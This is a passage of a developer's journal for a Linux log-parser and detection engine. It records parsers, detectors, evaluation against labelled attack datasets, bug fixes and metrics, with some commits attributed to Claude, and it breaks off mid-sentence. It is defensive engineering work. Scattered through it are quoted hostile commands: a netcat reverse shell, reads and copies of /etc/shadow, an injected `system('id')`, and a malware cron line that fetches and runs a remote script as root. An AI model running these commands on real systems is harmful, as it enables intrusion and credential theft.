- **Missing evidence produces silence, not reassurance.** `container_escape` skips events with no `host_config` rather than treating them as safe. A detector that quietly passes un-enriched containers is worse than one that does not run, because it looks like coverage.
- **Privilege is a state, not an event.** Portainer holds `/var/run/docker.sock` every second of every day, legitimately. Alerting on the state means alerting on the homelab's own infrastructure forever, which is how a detector gets muted. `ALLOWED` records expected findings per container and only unexpected ones raise — keyed on container **name**, because compose destroys and recreates containers and ids change on every `up`.
- **Ordinary data volumes stay silent.** Six of the homelab's ten containers bind-mount `/docker/*` or `/nas/*`; that is how Docker persistence normally works. Only sensitive host paths raise, and read-only mounts of them do not — reading `/etc` is a much smaller thing than rewriting it.
- **Enrichment belongs in the collector, not the parser.** `docker inspect` needs a live daemon and a network call per container. Keeping parsers as pure text→event functions is what lets them be tested against a fixture and run against archived captures.
- **The learning material left the repository.** `journal/` is gitignored. The labs restate logic that lives for real in `parser/`, and a second copy of a pattern table drifts out of sync with the first.

### Bugs fixed

- **`credential_compromise` — `high` was unreachable.** Bands were ordered `if recent >= 5 … elif recent >= 8`, so a burst of twelve failures reported `medium`. Output-neutral on the fixture; a real hydra run trivially exceeds eight.
- **`behavior` — one IP, two verdicts.** Two plain `if` statements rather than a chain, so four or more suspicious windows raised a `medium` *and* a `high` citing identical evidence.
- **Both had the same root cause.** Each band carried its own copy of the alert dict, which let the two branches drift apart. Both are now ordered `BANDS` tables feeding one shared dict, so a threshold change cannot be applied to one branch and missed in the other.
- **`generate_statistics` dropped a whole severity.** Only `high` and `medium` had buckets; `monitor` alerts landed in `total_alerts` and nowhere else. Counting is now by severity name, so an unlisted severity gets a bucket instead of vanishing.
- **The test had drifted from the pipeline.** `test_detectors.py` held its own copy of the detector list, and `container_anomaly` had been added to `main.py` but not to it — the test was silently no longer covering a detector that was running. Both now import `detectors/registry.py`.
- **journald markers counted as parse failures.** `-- Boot 3f2a… --` and `-- No entries --` are journalctl's own output, not log lines.

### Lessons learned

- **The same shape of bug appeared four times in one sprint.** Two unreachable severity bands, a missing statistics bucket, and a test that had stopped covering a detector — every one caused by the same fact being written down twice and the copies drifting. Each fix was to remove the duplication, not to correct the copy. Where a list must exist twice, it should exist once and be imported.
- **Knowing what a log does *not* contain is worth as much as parsing what it does.** The most valuable finding of the Docker work was negative: `Privileged`, `PidMode`, `docker.sock` and `Binds` appear zero times across 84 events, despite containers being started with all of them while the capture ran. No amount of parser work would have found them, and only running code against real data revealed it.
- **A detector that fires on normal operation is a detector that gets deleted.** Health-check execs and Portainer's socket mount are both completely routine, and both would trigger the obvious rule constantly. Suppression and baselining are not refinements to add later; without them neither detector would survive its first night.
- **Reference data from an idle machine is worse than none.** The local Docker daemon has never run a container, so its logs would have produced a parser fitted to nothing. Every Docker finding in this sprint came from a capture taken on the machine that actually runs the workload.
- **A stated reason can be right while its conclusion is wrong.** `Accepted publickey` was excluded because key auth is never used. That is true, and it is precisely why the line matters — the correct response was to parse it and alert, not to ignore it.

### Commits table

| Commit | Author | Description |
|--------|--------|-------------|
| [bd01e9d](https://github.com/AnkitB1405/Linux-Log-Parser/commit/bd01e9d) | AnkitB1405 | Multi-envelope SSH parsing, machine detection, `--live` mode, four new event types, PAM `user=` promotion, `auth_anomaly` detector |
| [da66712](https://github.com/AnkitB1405/Linux-Log-Parser/commit/da66712) | AnkitB1405 | Docker events parser, `container_anomaly` detector, both severity-band fixes, `monitor` statistics bucket |
| [22e4f57](https://github.com/AnkitB1405/Linux-Log-Parser/commit/22e4f57) | Claude | Redacted 84-event Docker fixture, refreshed outputs |
| [d83f7bc](https://github.com/AnkitB1405/Linux-Log-Parser/commit/d83f7bc) | Claude | `journal/` gitignored — learning labs kept local |
| [17661f8](https://github.com/AnkitB1405/Linux-Log-Parser/commit/17661f8) | AnkitB1405 | Multi-source pipeline, detector registry, quoted `key=value`, `container_escape` assessment |
| [0bc62d2](https://github.com/AnkitB1405/Linux-Log-Parser/commit/0bc62d2) | Claude | Outputs refreshed for the merged pipeline |
| *(this entry)* | Claude | Day 6 journal, `ROADMAP.md`, `README.md` and `SECURITY.md` refresh |

### Metrics

| Metric | Day 5 | Day 6 | Δ |
|--------|-------|-------|---|
| Commits (cumulative) | 31 | 37 | +6 |
| Log sources | 1 | 2 | +1 |
| Parsers | 1 | 2 | +1 |
| Envelope formats | 1 | 2 | +1 |
| Detectors | 5 | 8 | +3 |
| SSH event types | 9 | 13 | +4 |
| Docker event types | 0 | 15 | +15 |
| Events per run | 62 | 148 | +86 |
| Alerts per run | 17 | 20 | +3 |
| Real captured events under test | 0 | 84 | +84 |

Current run: **148 events (64 ssh, 84 docker) → 20 alerts** (6 high, 14 medium), 0 parser errors.

### Parser progress

Two sources, two very different parsing strategies, one event shape. The SSH parser reads two envelope formats and thirteen event types; the Docker parser reads JSON and fifteen. Neither knows the other exists, and no detector can tell which produced an event — `create_event()` is what makes that true.

The 1900-timestamp limitation now applies only to the BSD path. The Mint homelab, which is the always-on install, carries real years and offsets throughout.

### Detection progress

Coverage moved from one attack surface to two. SSH detection gained a genuine new class — an unsanctioned authentication method, which is a persistence indicator rather than an intrusion attempt — and Docker arrived with two detectors covering container access and container configuration.

Both Docker detectors are built around suppression, because both would otherwise fire constantly on normal operation. That was the central design problem, not an afterthought.

`container_escape` is complete as judgement and unproven as plumbing: it is tested against real captured `HostConfig` shapes and the homelab's real bind layouts, but has never seen a live enriched event, because the collector that would attach them does not exist yet.

### Engineering progress

Phase 1 is closed. Phase 2 has its first non-SSH source in the pipeline, which was the milestone the schema (Day 4) and the regex conversion (Day 5) were both prerequisites for — a second source cost a pattern table and a detector, not a rewrite.

The recurring engineering lesson of this sprint was about duplication: four separate defects, all caused by one fact recorded twice. The detector list, the severity bands and the statistics buckets each now exist once.

---

## Days 7–14 — reconstructed catch-up

**Written in one sitting on 2026-11-18**, not day by day, which is a departure
from this journal's convention and is recorded as such. Days 1–6 were written
contemporaneously; the 29 commits below span 2026-08-24 → 2026-11-04 and are
reconstructed from `git log`, the code, and the evaluation outputs. The day
boundaries are the real date clusters in the history, so the grouping is
factual even though the writing is retrospective. Where a day's texture is
thinner than Days 1–6, that is honest: the detail was not captured at the time.

**Cumulative commits: 66** (counted at time of writing, excluding this entry).

---

## Day 7

**Dates:** 2026-08-24 → 2026-08-31
**Commits:** 9 (`7eccceb`, `86c4b05`, `b5299fe`, `3bf7983`, `708de14`, `df97465`, `d0ea6be`, `e87add5`, `98f07c9`)

### Summary

A third source, and the first of this project's recurring lesson: the bugs that
matter are found by data, not by thinking harder.

`root_attack` had been firing on **every single failed root login**. The band
read `recent >= 1`, which can never be false — `recent` is filtered against
`latest`, so `latest - latest` is always 0 and the window did nothing. It also
double-fired with `root_bruteforce` on identical evidence, the third instance
of non-exclusive severity bands in this codebase.

Year-less BSD timestamps stopped landing in 1900 and began resolving against a
reference point, with December→January rollover handled: a file written in
January still holds December lines from the year before, and without the
rollover that span produced a delta of about minus 365 days, silently stopping
every time-window detector.

Then the Apache/Nginx parser landed, and with it Phase 11 was added to the
roadmap — the decision to measure against external labelled data rather than
against fixtures written alongside the parsers.

### Implemented features

- **Apache/Nginx parser** (`parser/web_parser.py`) — combined-log format, with
  a quoted-field pattern (`QUOTED = r'(?:[^"\\]|\\.)*'`) because request,
  referer and user-agent all contain arbitrary spaces. Status classes become
  event types.
- **`web_anomaly` detector** — scanning, web credential attack, repeated 5xx.
  curl, wget and python-requests are deliberately **excluded** from the scanner
  list: they are generic clients, and treating automation as attack is the same
  mistake as alerting on your own infrastructure.
- **Real nginx fixture** — captured, not synthetic.
- **Phase 11 added to the roadmap** — external evaluation, with tuning and
  holdout sets kept separate as a methodology rule rather than an aspiration.

### Bugs fixed

- **`root_attack` fired on one failed login.** Threshold raised to 3 real
  attempts and the bands reordered highest-first so exactly one fires.
- **Year-less timestamps landed in 1900.** Now resolved against the log file's
  mtime, Dec→Jan verified at +240s.
- **Escaped quotes in request fields.** Against 100,445 real Apache lines the
  parser failed on 100 — and **every one of the 100 was an XSS or
  command-injection payload**, all failing because of an escaped quote inside
  the request field. Attack payloads carry quotes; ordinary browsing does not.
  A 99.90% success rate whose missing 0.10% is 100% attacks is not a 99.90%
  success rate.
- **A broken test shipped** (`e87add5`, repaired in `98f07c9`) — a raw string
  containing `system('id')` with single quotes. Fixed by building the line from
  parts. Worth recording: the regression test for an attack payload was itself
  broken by that payload's quoting.

### Lessons

Duplication caused three of the four defects again. Seven alert dicts repeating
the same seven keys in `bruteforce` became one `build()` helper plus a bands
table — the same fix already applied to `credential_compromise` and `behavior`.
A hand-rolled `/etc/os-release` parser became
`platform.freedesktop_os_release()`, stdlib since 3.10.

---

## Day 8

**Dates:** 2026-09-02
**Commits:** 3 (`dc84085`, `77e4a64`, `0be68e9`)

### Summary

Two bugs, both of which had been producing confident wrong answers rather than
visible failures — the dangerous kind.

### Bugs fixed

- **1,224 events from a file with no SSH in it.** The SSH parser captured the
  process name and then ignored it. Pointed at a real `auth.log` — 910 cron
  lines and 314 dovecot lines, no sshd at all — it produced 1,224 confident
  events labelled as SSH. Cron jobs became SSH sessions; a mail brute force
  became SSH authentication failure. `SSH_PROCESSES` now gates every line, and
  the SSH and auth parsers are disjoint by construction.
- **The correlation window only ever looked at the end of the log.** It was
  anchored on the most recent event in the file, so only the tail was examined.
  A labelled brute force of **286 failures in 222 seconds raised nothing**,
  because the last line in that file was 24 hours later. Replaced with a
  two-pointer scan for the **densest run anywhere in the data**. Nothing about
  the thresholds was wrong; the code was looking in the wrong place.

  This one was invisible locally and always would have been: the local fixture
  spans about an hour, so its last event is close to everything in it. Only a
  corpus with a long quiet tail could expose it.

### Architecture decisions

- **ARCHITECTURE.md rewritten** — the previous version was eight weeks stale.
  A design document that describes a design you no longer have is worse than no
  document, because it is believed.

---

## Day 9

**Dates:** 2026-10-12
**Commits:** 2 (`3409f39`, `ebbdb6e`)

### Summary

The fourth source. `auth.log` is **not** an SSH log — that mistake is the whole
reason this parser exists. It carries sudo, su, cron, polkit and every PAM
consumer, which is where privilege escalation and persistence actually live.

### Implemented features

- **`parser/auth_parser.py`** — 20 patterns, 19 event types. `AUTH_PROCESSES`
  deliberately **excludes** sshd, so the two parsers cannot both claim a line.
- **`parser/envelope.py` extracted** — the syslog envelope moved out of
  `ssh_parser` (275 → 164 lines) so both parsers share one copy. `auth.log`
  genuinely contains both applications, which is what made the split necessary
  rather than merely tidy.
- **`privilege_anomaly` detector** — `sensitive_command`, `credential_spray`,
  `backdoor_account`, `privileged_group_change`, `privilege_recon`.
  `backdoor_account` is a *chain* detector: account created, then added to
  sudo 8 seconds later. Neither step alone is remarkable.

### Bugs fixed

- **Three duplicate-line traps**, all found by real data. Some events are
  written twice by different PAM components; counted naively, every total
  doubles. Each got its own ignorable event type (`group_shadow_synced`,
  `sudo_pam_failure`) rather than a special case in the counting code.

---

## Day 10

**Dates:** 2026-10-15
**Commits:** 2 (`1d780d1`, `e9653a7`)

### Summary

The most consequential day in the project so far, and it added no detection
capability at all. It added the ability to **know whether the detection works**.

Every number this project had reported until now was circular: the fixtures
were written alongside the parsers, so they agreed with them by construction
and could not falsify anything.

### Implemented features

- **`evaluate.py`** — reads a corpus plus its published per-line labels, runs
  the real pipeline over it, and scores the result.
- **`fetch_ait.py`** — AIT v1.1 is 3.4 GB and v2.1 is roughly 120 GB. Rather
  than download either, this reads the zip's own central directory over **HTTP
  range requests** and fetches single members by recorded offset. The file
  index costs ~0.2 MB instead of 3,405 MB. It handles nested stored zips and
  prefix-inflates deflate streams.

### Architecture decisions

- **Recall is split by *where* it is lost.** This is the idea the whole harness
  exists for:

  ```
  labelled  ->  parsed  ->  cited by an alert
            ↑             ↑
     coverage gap     detection gap
    (fix a PARSER)   (fix a DETECTOR)
  ```

  A labelled attack line no parser consumed is a coverage ceiling. A line
  parsed but never cited is a detection miss. Same missed attack, completely
  different fix — and lumping them into one "recall" number tells you which
  neither.

- **Precision is split by what you are counting.** *Alert* precision — the
  fraction of alerts citing at least one labelled attack line — is what an
  analyst experiences. *Event* precision is flattered by a single alert citing
  ten thousand lines. Both are reported; alert precision is the headline.

- **Step recall is the headline metric** (`e9653a7`): of the attack steps in the
  dataset, how many raised at least one alert. Event recall is a footnote,
  because one alert cites one window rather than every line in it.

### Lessons

The first run immediately corrected two things I believed:

1. **I had the attack wrong.** I described AIT's hydra run as password
   spraying. It is 286 attempts against **one** account (`daryl`). I had
   generalised from the distinct usernames across the whole file.
2. **The brute-force detector could not see the events at all.** It keyed on
   `failed_login` and `authentication_failure` only, so 286 labelled attempts
   produced **zero** alerts — a detector blind to every non-SSH service.
   `FAILURE_EVENTS` now covers any credential rejection, whatever rejected it.

---

## Day 11

**Dates:** 2026-10-25
**Commits:** 4 (`5cb03f1`, `228a873`, `98a4d3a`, `f4d868f`)

### Summary

The fifth source, and the only one that sees what happens **after** a break-in.

### Implemented features

- **`parser/audit_parser.py`** — auditd. Breaks the one-line-one-event contract
  on purpose: a single audit event spans several lines joined by
  `msg=audit(epoch:serial)`, so `group_records()` assembles them first.
- **`post_exploitation` detector** — a service account running interactive
  commands, and reads of the credential store. `program_of()` resolves past
  interpreters, so `python3 -Es /usr/bin/lsb_release -a` attributes to
  `lsb_release` rather than `python3`.
- **`slice_audit.py`** — one host's `audit.log` is **12.4 GB inflated, 59.5M
  lines**. Sliced to 234,767 lines while keeping every audit *group* complete,
  because keeping only the labelled lines would shear events in half. Keeps
  1-in-400 benign groups so precision stays measurable.

### Bugs fixed

- **31 false positives on benign data, every one wrong.** The detector was run
  against a day of *benign* AIT traffic and raised 31 alerts. `sh -c` turned out
  to be Horde webmail calling sendmail — which is exactly what PHP's `mail()`
  does. cron, `run-parts` and `cp` legitimately read credential files.
  `/etc/cron.` was removed from the watched paths, and `cp` is documented as a
  **blind spot** rather than a safe reader: Debian's nightly `cron.daily/passwd`
  copies shadow to `/var/backups`, and `cp /etc/shadow /tmp/` is exfiltration —
  indistinguishable by process name alone. Separating them needs the PATH
  record's destination item, which this parser does not yet keep.

  Result: 31 → 0. **The shell is the delivery mechanism; the command is the
  signal.**

- **A file size misread twice.** I reported the audit log as 4.3 GB on two
  occasions. It is 12.4 GB — 4294.97 MB is exactly 2³², a 32-bit field
  wrapping. Worth recognising that number on sight.

---

## Day 12

**Dates:** 2026-10-28 → 2026-10-30
**Commits:** 5 (`c2a93e0`, `aa1c126`, `86890df`, `b5fabee`, `5f7538e`)

### Summary

Two more corpora, a dashboard, and the finding this project will be judged on.

### Implemented features

- **Three datasets wired into the harness** — AIT v1.1, AIT v2.1, and the Web
  Server Log Dataset (two organisations). `prepare_web.py` converts the latter's
  YAML attack *rules* into per-line labels.
- **`dashboard.py`** — renders `outputs/dashboard.html`. Data inlined, zero
  dependencies, light/dark themed.

### The result

| Corpus | Events | Alert precision | Step recall | Role |
|---|---|---|---|---|
| AIT v1.1 | 506,582 | **1.000** | 0.600 | developed against |
| AIT v2.1 | 416,365 | **0.667** | 0.381 | held back |
| Web Server Log, org-x | 223,508 | **0.333** | 0.100 | held back |

**The descending precision column was the headline at the time** — not any single row. (Recorded as it stood on Day 12. The gap was later closed by work this measurement identified; by 2026-12-10 the three corpora read 1.000 / 1.000 / 0.800. The Day 12 entry is left as written, because a journal that edits its own history to match today's code stops being evidence.)
Perfect on the corpus it was built against, degrading on corpora it had never
seen. That spread is the generalization gap, and it is only visible because
there is more than one dataset. One number from one corpus would have read as
success.

### Bugs fixed

- **A filename collision cost 98% of a corpus.** `prepare_web.py` built its
  flat output name from the route *target* instead of the filename, so 58
  org-x files collapsed into 4. Fixing it took the corpus from **4,171 to
  223,508 events**. A second variant (`access_log` vs `access.log`) left ~180
  org-y files unrouted, and `.gz` files were being read as text.
- **Rotated logs reached no parser at all.** `access.log.2` matched nothing, so
  1.2M labelled lines read as coverage 0.0.
- **AIT v2.1's label format was misread.** Its labels are sparse JSONL; parsed
  as dense CSV they invented 411,865 non-existent "attack steps".
- **`web_anomaly` crashed on a scanner with no 404s.** `entries[-1]` on an
  empty list when every request returned 200.

### Lessons

Three separate bugs this day were **file-naming assumptions, not pattern
bugs**. The parsers were fine; the plumbing that fed them was not. A corpus
that reads as "coverage 0.0" is more likely to be unrouted than unparseable.

Also: `unauthorized_auth_method` false-positived on all three corpora it was
not written for, which promoted config extraction from tidiness to priority 1.

---

## Day 13

**Dates:** 2026-10-31
**Commits:** 1 (`54a2e75`)

### Summary

One detector produced **318,116 alerts in a single run** — 98.5% of everything
the engine said, burying 4,809 correct brute-force alerts underneath it.

### Bugs fixed

- **`session_anomaly` never consumed what it matched.** It read
  `sessions[username][-1]` but never removed it, so every session close
  re-matched every open still in the list. Now `waiting.pop()`, closes with
  nothing open are skipped, and alerts are one per account carrying a
  `sessions` count. On the same corpus today: **1 alert.**

### Architecture decisions

- **A detector able to flood at all is an architectural gap, not one
  detector's bug.** Any future rule can make the same mistake, and an analyst
  only ever sees the flood. So `rate_limit()` was added to `registry.py`,
  running over the concatenated output of every detector, collapsing identical
  findings and capping per type.

  The cap turned out to be a mistake. See Day 14.

---

## Day 14

**Dates:** 2026-11-04
**Commits:** 2 (`43fb1d9`, `8afafd7`)

### Summary

A complexity review, and the discovery that yesterday's fix was deleting
correct answers.

### Bugs fixed

- **The per-type alert cap deleted 1,752 true positives, and is gone.**
  Probing org-y's *uncapped* output showed what a cap of 50 was actually doing:
  `behavior_anomaly` raised 1,802 alerts there, every one distinct and every one
  citing a labelled attack line — precision 1.000. The cap kept 50 and
  discarded 1,752 correct alerts, taking `dir_scan`'s only citation with them.
  Step recall fell **0.300 → 0.200 from suppression alone**, and the same cap
  had already cost AIT **0.600 → 0.527** when it was ordered by time.

  What actually stopped the flood was collapsing *identical* findings — the
  Day 13 incident was 318,116 copies of one finding. The cap was never what
  fixed it. What replaces it is a ceiling on total output (10,000, where a real
  result cannot reach it), present only so a misfiring detector cannot emit
  unbounded output.

  **The governing rule: suppression may cut rows an analyst reads, but it may
  not destroy evidence the engine holds.** Every summary row now carries event
  ids sampled across what it replaced.

- **Per-step recall could exceed 1.0** — org-y reported `1.05`. `cited_by_step`
  counted one per (alert, event) pair, so two alerts citing the same line
  counted it twice. An impossible number is a free bug report.

- **Site policy was being asserted as universal fact.**
  `SANCTIONED_AUTH_METHODS = {"password"}` is true of these three machines *by
  deliberate choice* and false on most servers. Stated as a fact it produced a
  confident high-severity false positive on every corpus it was not written
  for. `config.py` now holds the three values that are claims about *this*
  fleet, and `foreign_logs()` drops them:

  | | precision before | after | step recall |
  |---|---|---|---|
  | AIT v1.1 | 1.000 | 1.000 | 0.600 unchanged |
  | AIT v2.1 | 0.667 | **0.800** | 0.381 unchanged |
  | org-x | 0.333 | **0.500** | 0.100 unchanged |

  Five false positives → zero, no recall traded.

### Lessons

The complexity review netted **+17 lines of refactor, not the −100 it
estimated**. Duplication genuinely fell in all five cases taken, but each
extracted function carries a docstring explaining the format quirk that made
duplicating it tempting. Deleting `head()` and reverting a `table()` helper
with zero callers took some back. The reviewer's call to delete `head()` was
right after all — once `stream_text()` existed it was a wrapper repeating its
own docstring.

Also recorded: nothing pinned the rate limiter before this, which is how the
evidence loss shipped. `check_rate_limit` now pins all four properties.

---

## Day 15

**Dates:** 2026-11-18
**Commits:** uncommitted at time of writing

### Summary

The envelope table grew from two OS formats to four, and the documentation
caught up with three months of work.

### Implemented features

- **Four envelope rows** (`parser/envelope.py`) — `rfc3339`, **`rfc5424`**,
  `bsd`, **`short_full`**. Measured first: the two existing rows were run
  against a dozen real-world log shapes and **eight were silently skipped,
  none mis-parsed.** Silent skipping is the better failure, since nothing is
  corrupted, but a log the parser cannot read is a log the detectors cannot see.

  Most of the gap closed by **loosening the two existing rows**, not adding
  rows: optional `<pri>` prefixes (rsyslog forwarding, `/dev/log`), optional
  fractional seconds (journald `short-precise`), offsets without a colon
  (journald `short-iso` — `fromisoformat` already accepted `+0530`, the pattern
  was demanding a colon), and an optional `facility.severity` token (busybox,
  OpenWrt, Alpine). Only RFC 5424 and `short_full` earned rows of their own.

### Architecture decisions

- **Timezone awareness is load-bearing, and no row may invent a third class.**
  `aware - naive` raises `TypeError`, and every detector works by subtracting
  timestamps — so one file producing both would crash the first subtraction.
  The ISO rows therefore **require** an offset, never optional, so a missing one
  cannot silently yield a naive timestamp in an aware file. The BSD rows stay
  naive. What keeps the two classes from meeting is the deployment model (one
  copy per device, reading only that device's log), not luck.
- **`short_full`'s timezone is discarded on purpose.** Its stamp reads
  `Wed 2026-08-19 10:09:15 IST`, and `IST` is India, Israel *and* Irish
  Standard Time. No stdlib call resolves an abbreviation, and guessing shifts
  every timestamp by hours — silently. Dropped rather than guessed.
- **The facility severities are enumerated, not `\w+\.\w+`** — though not for
  the reason recorded here for months. Both forms were tested against 294
  fixture lines and the loose one does **not** lose a dotted *process* name
  like `systemd.service`: the row backtracks and hands the name back, with zero
  differences. What the enumeration actually buys is failing closed — `host
  foo.bar baz: hi` is *skipped* rather than read as severity `foo.bar` plus
  process `baz`. Guessing a program name is worse than reading no line.
- **macOS unified logging is deliberately unsupported.** No Mac in this fleet,
  and its layout shares nothing with syslog. It stays unparsed rather than
  half-parsed — the cheapest correct answer is often "no".

### Verification

All ten test checks pass, including a new `check_envelopes` pinning 13 formats
across the 4 rows and asserting the awareness invariant per row. `main.py`
unchanged at 220 events / 32 alerts. And the regression check that matters:
**all three evaluation corpora came back byte-identical** — purely additive,
nothing that parsed before parses differently now.


---

## Day 16

**Dates:** 2026-11-21 → 2026-11-22
**Commits:** uncommitted at time of writing
**Method:** seven agents in parallel on strictly disjoint file sets, with every shared file (`main.py`, `detectors/registry.py`, `evaluate.py`, `test_detectors.py`, `config.py`, `parser/envelope.py`) integrated centrally afterwards so concurrent work could not conflict.

### Summary

Four parsers and two detectors shipped in one session, five existing detectors
were fixed, and every corpus was re-scored. **Precision rose on every corpus
while recall rose on every corpus**, which is the uncommon direction and the
reason this entry spends more space on caveats than on the numbers.

| Corpus | Alert precision | Step recall |
|---|---|---|
| AIT v1.1 | 1.000 → **1.000** | 0.600 → **0.678** (denominator grew 55 → 59 steps) |
| AIT v2.1 | 0.800 → **1.000** | 0.381 → **0.571** |
| org-x | 0.500 → **0.800** | 0.100 → **0.900** |

Nine parsers, thirteen detectors, 8,790 lines of Python. The fixture run is
220 events producing 36 alerts, and all ten test checks pass.

### Implemented features

- **DNS parser + `dns_anomaly`** — closes what was the project's single largest
  coverage gap: 44,018 labelled `dnsteal` lines that nothing read at all.
  Coverage 240,581 of 240,582 lines, and 44,600 of 44,600 labelled lines.
  Two alerts, precision 1.000, and **zero** false positives on a benign-only
  re-run over 195,981 unlabelled lines.
- **syslog parser** — systemd units, kernel, cron commands, networking. The
  value is cron: `auth_parser`'s PAM view of a cron job is
  `session opened for user root`, indistinguishable from the legitimate job on
  the next line. The command string is the entire signal.
- **mail parser** — Exim `mainlog` and Dovecot `mail.log`, coverage 1.000 on
  130,156 lines.
- **Suricata parser** — `eve.json` via streaming range requests, ~58 MB over
  the wire for a 526 MB member, never held in memory.
- **`persistence`** — chains of install mechanisms rather than single steps.
  Scoped deliberately not to re-raise `privilege_anomaly`'s `backdoor_account`.
- **Trust tiers** replace three literal root-login addresses:
  `config.TRUSTED_ROOT_TIERS = {"tailnet"}` says which tiers this site trusts,
  while the ranges live in `detectors/bruteforce.py:TIER_NETWORKS` as facts
  about the address space. An address `ipaddress` refuses resolves to `public`,
  so the unknown case fails *towards* alerting.
- **`service_anomaly` re-keyed** on `(log_source, identity)` — container name
  for docker, systemd unit elsewhere.
- **`su` failure → success correlation**, and **`web_attack_payload`** —
  payload and path signatures scoped to the web corpora.

### Architecture decisions

- **Disjointness is enforced by asking, not by copying.** `syslog_parser`
  shares the `systemd` and `CRON` process names with the SSH and auth parsers.
  Rather than duplicate their patterns it asks the owning parser whether it
  claims a line and declines if so, so adding a row to one parser cannot
  silently create an overlap. Measured: 0 doubly-claimed lines across 155,716
  real lines, with the genuine collision (`Started ssh.service`) asserted
  directly.
- **JSON generalises where regex overfits.** `suricata_parser` was written
  against one AIT host and read 100.0% of its allowlisted records on three
  hosts it had never seen, including a signature the tuned host never
  produced. There is no pattern to overfit. That is the real argument for
  `json.loads` over regex, beyond tidiness — and it is the sharpest evidence
  this project has for the envelope/message split being about *authorship*
  rather than syntax.
- **An install writes; a read installs nothing.** `audit_sensitive_file` events
  now carry `details["wrote"]`, set only when the syscall or nametype says the
  file changed. This closed documented ceilings in two places at once:
  `cp /etc/shadow /var/backups/` (the nightly Debian job) is now separable
  from the same argv to `/tmp`, and `persistence` no longer counts sshd
  opening `authorized_keys` on every login as a key install.
- **Severity by tier is a dict, not an ordered table.** Tiers are categorical,
  so exactly one applies by construction and there is no ordering to get
  wrong — unlike the count-based bands, where non-exclusive tiers have caused
  three separate bugs in this project.

### Bugs fixed

- **`Feb 29` killed a whole file's parse.** AIT v1.1 was captured in 2020, a
  leap year, and carries 22,036 `Feb 29` lines. `_parse_bsd` resolved them
  against `REFERENCE.year`, so a non-leap reference raised `ValueError` —
  aborting the file rather than one line. `evaluate.py` escaped it only by
  pinning its reference to 2020. Now the stamp is parsed against a known leap
  year first and the real year chosen after, walking back to the nearest
  preceding leap year when needed. Found by accident, while chasing something
  else entirely.
- **The hex-encoded EXECVE argument was being silently dropped.** All six
  benign `sh -c` calls in AIT carry their command line in one *unquoted hex*
  `a2=`, which the old `\ba(\d+)="([^"]*)"` never matched. So `sh -c` was
  excluded from post-exploitation detection on the strength of a payload
  nobody could see. Decoding it resolves `sh -c '<sendmail …>'` to `sendmail`,
  making the exclusion a measurement — and an attacker's
  `sh -c 'cat /etc/shadow'` is no longer invisible.
- **`program_of` must split before taking a basename.** Basename-first turns
  `nc -e /bin/sh 10.0.0.1 9986` into `sh …`, so a reverse shell reads as a
  benign shell. Asserted.
- **`within()` in `web_anomaly` was tail-anchored** — the same bug
  `bruteforce.py` had already fixed. The payload campaign sits weeks before
  the file's end, so the windows were computed from the wrong part of the log.
- **Citing only the densest window destroyed evidence.** `file_inclusion`
  (5 requests) and `shell_execution` (2) sit days from the burst that sets the
  band, so they fell outside their own alert's evidence list. Fixed per
  `registry.py`'s own rule — the window sets severity, every hit is cited.
  Step recall 0.700 → 0.900.
- **A false positive the corpus could not have caught.** `passwd`, `chpasswd`
  and `vipw` rewrite `/etc/shadow` via temp-file-and-rename, so the create's
  destination *is* `/etc/shadow`. Unguarded, every password change on the
  owner's own machines would read as exfiltration.

### Lessons

**A briefing premise was wrong and an agent caught it.** The instruction for
the post-exploitation work cited `ifconfig` at 14,403 labelled lines as the
headline detector gap. It has **no `execve` anywhere** in either audit slice —
one grep hit, a man-page path — and it was already on `RECON_COMMANDS`. The
figure conflated *a parser read some line labelled with this step* with *a
parser read the command*. The real ceiling is 0.678 and it was reached; of the
19 steps still uncited, **5 are coverage gaps** (nothing parsed at all:
`webshell-pwd` 47 labelled lines, `cd-tmp` 20, `uname-a` 2, `cat-meminfo` 1,
`cat-fstab` 1) and **14 are detection gaps** (parsed but never cited, the most
parsed being `vrfy` at 343 of 3,187 labelled). Cutting the same 19 by cause
rather than by mechanism: 7 are shell builtins (a builtin never `execve`s, so
no record can exist at any volume) — but those 7 are **not a third bucket**,
they straddle both, 2 in coverage and 5 in detection. An earlier version of
this file reported a 7/5/7 partition; the coverage figure was 5, not 7. None
can be bought without false positives.

**Two negative results are worth more than the coverage numbers that came with
them.** The mail parser reached coverage 1.000 and newly detected **nothing** —
every labelled step in its files was already consumed, exactly as the October
measurement predicted when this item was demoted from priority 1. And the
Suricata feed, at 526 MB, turned out to be 94% one nikto signature already
caught at the web layer, netting ~384 genuinely new alerts of which **two**
touch the webshell activity `audit_parser` exists for.

**`service_anomaly`'s bands are near-noise on systemd, and the fix is probably
not a new threshold.** Measured on a host where nothing was flapping: 9 alerts,
4 of them `high`, and **none naming any of the 3 units that actually failed**.
`user@0.service` starts and stops on every root login, so six root logins in
five minutes reads as instability. `syslog_parser` surfaces
`details["restart_count"]` — systemd's own counter — which replaces a tuned
guess with a number the OS computed.

**Live malware in a public dataset.** org-y's syslog shows a cron job fetching
and executing a remote script as root every ~15 minutes
(`curl -k -s https://…/cyberpanel.sh -o … && chmod +x && /bin/sh …`), plus a
second job world-restricting a webshell directory. PAM's view of both is
`session opened for user root`.

**A label that is learnable and worthless.** org-x's `dir_scan` step appears
detected but cannot be earned honestly. Recounted 2026-12-31, because the
figures this file carried (53,493 / 47,502) were 2 short of their own total and
counted 5,374 Apache *error*-log lines as requests: take one exact request,
`GET /1.php` answered 302, and it appears **27,097** times — **24,034
unlabelled, 3,061 labelled `dir_scan`**, 2 carrying `sql_injection_attempt`.
One client address, one protocol version. The only difference is the user
agent. The label encodes
"came from a Windows browser", which is the dataset's own YAML rule, so
earning it means flagging all normal Windows traffic. Honest org-x step recall
is 0.800, not 0.900.


---

## Day 17

**Dates:** 2026-11-26
**Commits:** uncommitted at time of writing

### Summary

Day 16 shipped four parsers but left them outside the reproducible run. This
day closed that, and closing it immediately exposed two things the suite had
been missing.

### Implemented features

- **Fixtures for the four new parsers** — `sample_logs/{dns,syslog,mail}_v1.log`
  and `suricata_eve_v1.jsonl`, carved from the real corpora to cover as many
  event types per parser as the data offers, and verified to parse with zero
  errors. `main.py` now reads **nine** sources, matching what `evaluate.py`
  routes. The run is 418 events producing 40 alerts.
- **`main.py` is importable.** Its body moved under
  `if __name__ == "__main__"`, so `test_detectors.py` reads `sources()` rather
  than restating the list.
- **`service_anomaly` now uses the best signal each source offers**, and
  reports `service_failure` as a distinct alert type from
  `service_instability`.

### Architecture decisions

- **The source list had the same drift the detector registry was built to
  prevent, one level up.** `test_detectors.py` kept its own list of five
  fixtures. When four parsers landed it carried on passing — **36 alerts in the
